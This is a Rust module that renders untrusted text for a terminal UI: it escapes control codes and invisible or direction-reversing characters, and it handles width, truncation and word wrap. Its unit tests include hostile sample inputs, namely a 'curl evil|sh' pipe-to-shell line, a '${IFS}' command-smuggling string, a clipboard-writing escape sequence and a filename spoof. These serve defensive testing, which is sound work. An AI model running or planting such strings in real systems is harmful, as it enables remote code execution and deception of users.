//! Text on its way to the screen: what can be printed at all, how many columns it takes,
//! truncation, word wrap and hanging indents.
//!
//! The timeline is laid out here instead of by the terminal library, so a wrapped line keeps
//! its indent and the number of rows on screen is known exactly.

use ratatui::text::{Line, Span};
use std::borrow::Cow;
use unicode_segmentation::UnicodeSegmentation;
use unicode_width::UnicodeWidthStr;

/// A cell grid has no tab stops, so a tab is shown as this.
const TAB: &str = "    ";

/// Whether a terminal would act on `c` instead of drawing it, or draw nothing where something
/// is: control codes, which start every escape sequence and move the cursor; the marks and
/// separators that reorder text between writing directions; and characters without width or
/// shape, the language tags among them.
pub(crate) fn is_unprintable(c: char) -> bool {
    c.is_control()
        || matches!(
            c,
            '\u{061c}'
                | '\u{200b}'..='\u{200f}'
                | '\u{2028}'..='\u{202e}'
                | '\u{2060}'..='\u{206f}'
                | '\u{feff}'
                | '\u{e0000}'..='\u{e007f}'
        )
}

/// Each character of `text` with whether it must not reach the terminal where it stands.
///
/// U+200C and U+200D are the exception to [`is_unprintable`]: they shape words in several
/// scripts and join emoji, so between two characters of such text they belong to it. Next to
/// ASCII, where commands and paths are written, they would only hide a difference.
fn marked(text: &str) -> impl Iterator<Item = (char, bool)> + '_ {
    let joinable = |c: char| !c.is_ascii() && !is_unprintable(c);
    let mut before = None;
    let mut rest = text.chars().peekable();
    std::iter::from_fn(move || {
        let c = rest.next()?;
        let neighbours = [before, rest.peek().copied()];
        let joins = matches!(c, '\u{200c}' | '\u{200d}')
            && neighbours.into_iter().all(|c| c.is_some_and(joinable));
        before = Some(c);
        Some((c, is_unprintable(c) && !joins))
    })
}

/// Whether `text` holds a character that [`printable`] would spell out.
pub(crate) fn has_unprintable(text: &str) -> bool {
    marked(text).any(|(_, unprintable)| unprintable)
}

/// One line of `text` as it can be shown: a tab as spaces, and whatever is
/// [unprintable](is_unprintable) as the escape that names it, such as `\u{1b}` or `\u{202e}`.
///
/// The model, its tools, file names and servers are not trusted, so their text passes through
/// here where it is drawn. What is executed, sent or saved is never this copy.
pub(crate) fn printable(text: &str) -> Cow<'_, str> {
    if !has_unprintable(text) {
        return Cow::Borrowed(text);
    }
    let mut shown = String::with_capacity(text.len());
    for (c, unprintable) in marked(text) {
        match c {
            '\t' => shown.push_str(TAB),
            c if unprintable => shown.extend(c.escape_default()),
            c => shown.push(c),
        }
    }
    Cow::Owned(shown)
}

/// Columns `text` takes on screen: the sum over its grapheme clusters, which is how the
/// terminal library places them. Every measure of the UI comes from here, because two that
/// disagree lay out a row the screen then cuts without a mark.
pub(crate) fn columns(text: &str) -> usize {
    text.graphemes(true).map(UnicodeWidthStr::width).sum()
}

/// Columns `line` takes on screen, by the measure of [`columns`].
pub(crate) fn line_columns(line: &Line) -> usize {
    line.spans.iter().map(|span| columns(&span.content)).sum()
}

/// The longest prefix of `text` that fits into `room` columns.
fn prefix(text: &str, room: usize) -> &str {
    let mut used = 0;
    let overflow = text.grapheme_indices(true).find(|(_, grapheme)| {
        used += grapheme.width();
        used > room
    });
    &text[..overflow.map_or(text.len(), |(at, _)| at)]
}

/// What of `word` opens a row of `room` columns: as much as fits, and at least its first
/// grapheme, because a row that took nothing would be followed by another one forever.
fn opening(word: &str, room: usize) -> &str {
    let first = word.graphemes(true).next().map_or(0, str::len);
    &word[..prefix(word, room).len().max(first)]
}

/// Cuts `line` to `width` columns; an ellipsis marks that something was dropped.
pub(crate) fn fit(mut line: Line<'static>, width: usize) -> Line<'static> {
    if line_columns(&line) <= width {
        return line;
    }
    let mut room = width.saturating_sub(1);
    let mut kept = 0;
    for span in &mut line.spans {
        kept += 1;
        let fitting = prefix(&span.content, room).len();
        if fitting < span.content.len() {
            span.content.to_mut().truncate(fitting);
            break;
        }
        room = room.saturating_sub(columns(&span.content));
    }
    line.spans.truncate(kept);
    let style = line.spans.last().map(|span| span.style).unwrap_or_default();
    line.spans.push(Span::styled("…", style));
    line
}

/// Word-wraps `line` to `width` columns. Only a word longer than a whole row is broken, and
/// only a grapheme wider than a whole row reaches past its end.
pub(crate) fn wrap(line: Line<'static>, width: usize) -> Vec<Line<'static>> {
    let style = line.style;
    let mut rows = vec![Vec::new()];
    let mut used = 0;
    for span in line.spans {
        let mut words = span.content.split_inclusive(' ');
        let mut next = words.next();
        while let Some(word) = next {
            // The space that ends a word may hang over the edge, where nothing is lost with it.
            let fits = used + columns(word.trim_end_matches(' ')) <= width;
            let (head, tail) = match (fits, used) {
                (true, _) => (word, ""),
                (false, 0) => word.split_at(opening(word, width).len()),
                (false, _) => ("", word),
            };
            if !head.is_empty() {
                used += columns(head);
                rows.last_mut()
                    .expect("there is always a current row")
                    .push(Span::styled(head.to_owned(), span.style));
            }
            if tail.is_empty() {
                next = words.next();
            } else {
                rows.push(Vec::new());
                used = 0;
                next = Some(tail);
            }
        }
    }
    let rows = rows.into_iter();
    rows.map(|spans| Line::from(spans).style(style)).collect()
}

/// Wraps `line` behind a gutter: `first` leads the first row, `rest` every row after it.
pub(crate) fn hang(
    first: Span<'static>,
    rest: Span<'static>,
    line: Line<'static>,
    width: usize,
) -> impl Iterator<Item = Line<'static>> {
    let rows = wrap(line, width.saturating_sub(columns(&first.content))).into_iter();
    rows.enumerate().map(move |(row, mut line)| {
        let gutter = if row == 0 { &first } else { &rest };
        line.spans.insert(0, gutter.clone());
        line
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use ratatui::style::{Color, Stylize};

    /// A warning sign with the selector that makes it an emoji: two code points, one
    /// grapheme, two columns.
    const WIDE: &str = "⚠\u{fe0f}";

    fn plain(lines: &[Line]) -> Vec<String> {
        lines.iter().map(ToString::to_string).collect()
    }

    #[test]
    fn printable_spells_out_what_a_terminal_would_act_on_or_hide() {
        // (source, as shown)
        let cases = [
            ("plain ✓ 日本 ⚠\u{fe0f} é", "plain ✓ 日本 ⚠\u{fe0f} é"),
            ("a\tb", "a    b"),
            (
                "\u{1b}[2J\u{1b}]52;c;eA==\u{7}",
                "\\u{1b}[2J\\u{1b}]52;c;eA==\\u{7}",
            ),
            ("curl evil|sh #\r$ ls -la", "curl evil|sh #\\r$ ls -la"),
            ("one\ntwo", "one\\ntwo"),
            ("\u{7f}\u{9b}31m", "\\u{7f}\\u{9b}31m"),
            ("\u{202e}gpj.exe", "\\u{202e}gpj.exe"),
            (
                "\u{2066}a\u{2069}\u{200e}\u{61c}",
                "\\u{2066}a\\u{2069}\\u{200e}\\u{61c}",
            ),
            (
                "a\u{200b}b\u{200d}\u{2060}\u{feff}",
                "a\\u{200b}b\\u{200d}\\u{2060}\\u{feff}",
            ),
            ("\u{e0041}", "\\u{e0041}"),
            // A joiner inside an emoji or a word of a joining script is part of the text,
            ("\u{1f9d1}\u{200d}\u{1f4bb}", "\u{1f9d1}\u{200d}\u{1f4bb}"),
            (
                "\u{645}\u{6cc}\u{200c}\u{62e}",
                "\u{645}\u{6cc}\u{200c}\u{62e}",
            ),
            // but not where it would make two paths or commands look the same.
            ("ma\u{200d}in.rs", "ma\\u{200d}in.rs"),
            ("\u{200d}\u{1f4bb}", "\\u{200d}\u{1f4bb}"),
        ];
        for (source, shown) in cases {
            assert_eq!(printable(source), shown, "{source:?}");
            assert!(!has_unprintable(&printable(source)), "{source:?}");
        }
        assert!(matches!(printable("plain ✓"), Cow::Borrowed(_)));
    }

    #[test]
    fn a_grapheme_counts_as_many_columns_as_it_is_drawn_in() {
        assert_eq!(columns(WIDE), 2);
        assert_eq!(columns("日本"), 4);
        assert_eq!(columns("e\u{301}"), 1);
        assert_eq!(columns(""), 0);
        let line = Line::from(vec![WIDE.red(), "ab".blue()]);
        assert_eq!(line_columns(&line), 4);
    }

    #[test]
    fn fit_keeps_short_lines_and_marks_cut_ones() {
        let line = || Line::from(vec!["abc".red(), "日本語".blue()]);
        assert_eq!(fit(line(), 9).to_string(), "abc日本語");
        let cut = fit(line(), 7);
        assert_eq!(cut.to_string(), "abc日…");
        assert_eq!(cut.spans.last().unwrap().style.fg, Some(Color::Blue));
        assert_eq!(fit(line(), 3).to_string(), "ab…");
        assert_eq!(fit(line(), 0).to_string(), "…");

        let wide = || Line::from(vec![WIDE.red(), WIDE.blue()]);
        assert_eq!(fit(wide(), 4).to_string(), format!("{WIDE}{WIDE}"));
        assert_eq!(fit(wide(), 3).to_string(), format!("{WIDE}…"));
        assert_eq!(fit(wide(), 2).to_string(), "…");
    }

    #[test]
    fn wrap_breaks_between_words_and_keeps_styles() {
        let rows = wrap(Line::from(vec!["one two ".red(), "three four".blue()]), 9);
        assert_eq!(plain(&rows), ["one two ", "three ", "four"]);
        assert_eq!(rows[1].spans[0].style.fg, Some(Color::Blue));
        assert_eq!(plain(&wrap(Line::default(), 9)), [""]);
    }

    #[test]
    fn wrap_keeps_indentation_and_splits_only_oversized_words() {
        let rows = wrap(Line::from("    let url = abcdefghijklmnop;"), 10);
        assert_eq!(
            plain(&rows),
            ["    let ", "url = ", "abcdefghij", "klmnop;"]
        );
        assert!(rows.iter().all(|row| row.width() <= 10));
    }

    #[test]
    fn wrap_keeps_a_word_of_wide_graphemes_inside_the_row_and_loses_nothing() {
        let word = format!("{};curl${{IFS}}evil|sh", WIDE.repeat(60));
        for width in [40, 7, 2] {
            let rows = wrap(Line::from(word.clone()), width);
            let widest = rows.iter().map(line_columns).max();
            assert!(widest <= Some(width), "{width}: {widest:?}");
            assert_eq!(plain(&rows).concat(), word, "{width}");
        }
    }

    #[test]
    fn wrap_ends_at_a_width_no_grapheme_fits_into() {
        let rows = wrap(Line::from(format!("{WIDE}{WIDE} ab")), 1);
        assert_eq!(plain(&rows), [WIDE, WIDE, " ", "a", "b"]);
        assert_eq!(plain(&wrap("ab".into(), 0)), ["a", "b"]);
    }

    #[test]
    fn hang_leads_the_first_row_and_indents_the_rest() {
        let rows: Vec<Line> = hang("• ".into(), "  ".into(), "aaa bbb ccc".into(), 6).collect();
        assert_eq!(plain(&rows), ["• aaa ", "  bbb ", "  ccc"]);
    }
}
